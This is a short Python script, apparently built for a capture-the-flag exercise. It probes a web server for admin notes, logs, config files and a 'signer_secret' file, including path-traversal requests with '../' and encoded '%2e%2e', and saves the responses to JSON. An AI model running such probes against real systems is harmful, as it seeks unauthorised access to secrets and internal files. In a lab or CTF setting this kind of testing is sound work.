#!/usr/bin/env python3
import argparse
import hashlib
import json
import urllib.parse
import urllib.request


def fetch(base, path):
    url = urllib.parse.urljoin(base.rstrip("/") + "/", path)
    req = urllib.request.Request(url, headers={"User-Agent": "codex-ctf-runtime-artifact/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            raw = r.read()
            return {"path": path, "status": r.status, "url": r.geturl(), "headers": dict(r.headers.items()), "len": len(raw), "sha256": hashlib.sha256(raw).hexdigest(), "preview": raw[:500].decode("utf-8", "replace")}
    except urllib.error.HTTPError as e:
        raw = e.read()
        return {"path": path, "status": e.code, "url": url, "headers": dict(e.headers.items()), "len": len(raw), "sha256": hashlib.sha256(raw).hexdigest(), "preview": raw[:500].decode("utf-8", "replace")}
    except Exception as e:
        return {"path": path, "error": type(e).__name__, "message": str(e), "url": url}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--out", default="live_runtime_artifact_probe.json")
    args = ap.parse_args()
    paths = [
        "admin-note.txt",
        "data/admin-note.txt",
        "app/data/admin-note.txt",
        "logs/uov-selftest.log",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "run/whcms/signer_secret",
        "uov_meta.json",
        "uov-selftest.log",
        ".well-known/admin-note.txt",
        "post/../data/admin-note.txt",
        "post/%2e%2e/data/admin-note.txt",
        "public/../data/admin-note.txt",
    ]
    results = []
    for path in paths:
        res = fetch(args.base, path)
        results.append(res)
        print(path, "->", res.get("status", res.get("error")), "len", res.get("len"), "ctype", res.get("headers", {}).get("Content-Type"), "preview", repr(res.get("preview", "")[:140]))
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump({"base": args.base, "results": results}, f, indent=2, sort_keys=True)


if __name__ == "__main__":
    main()
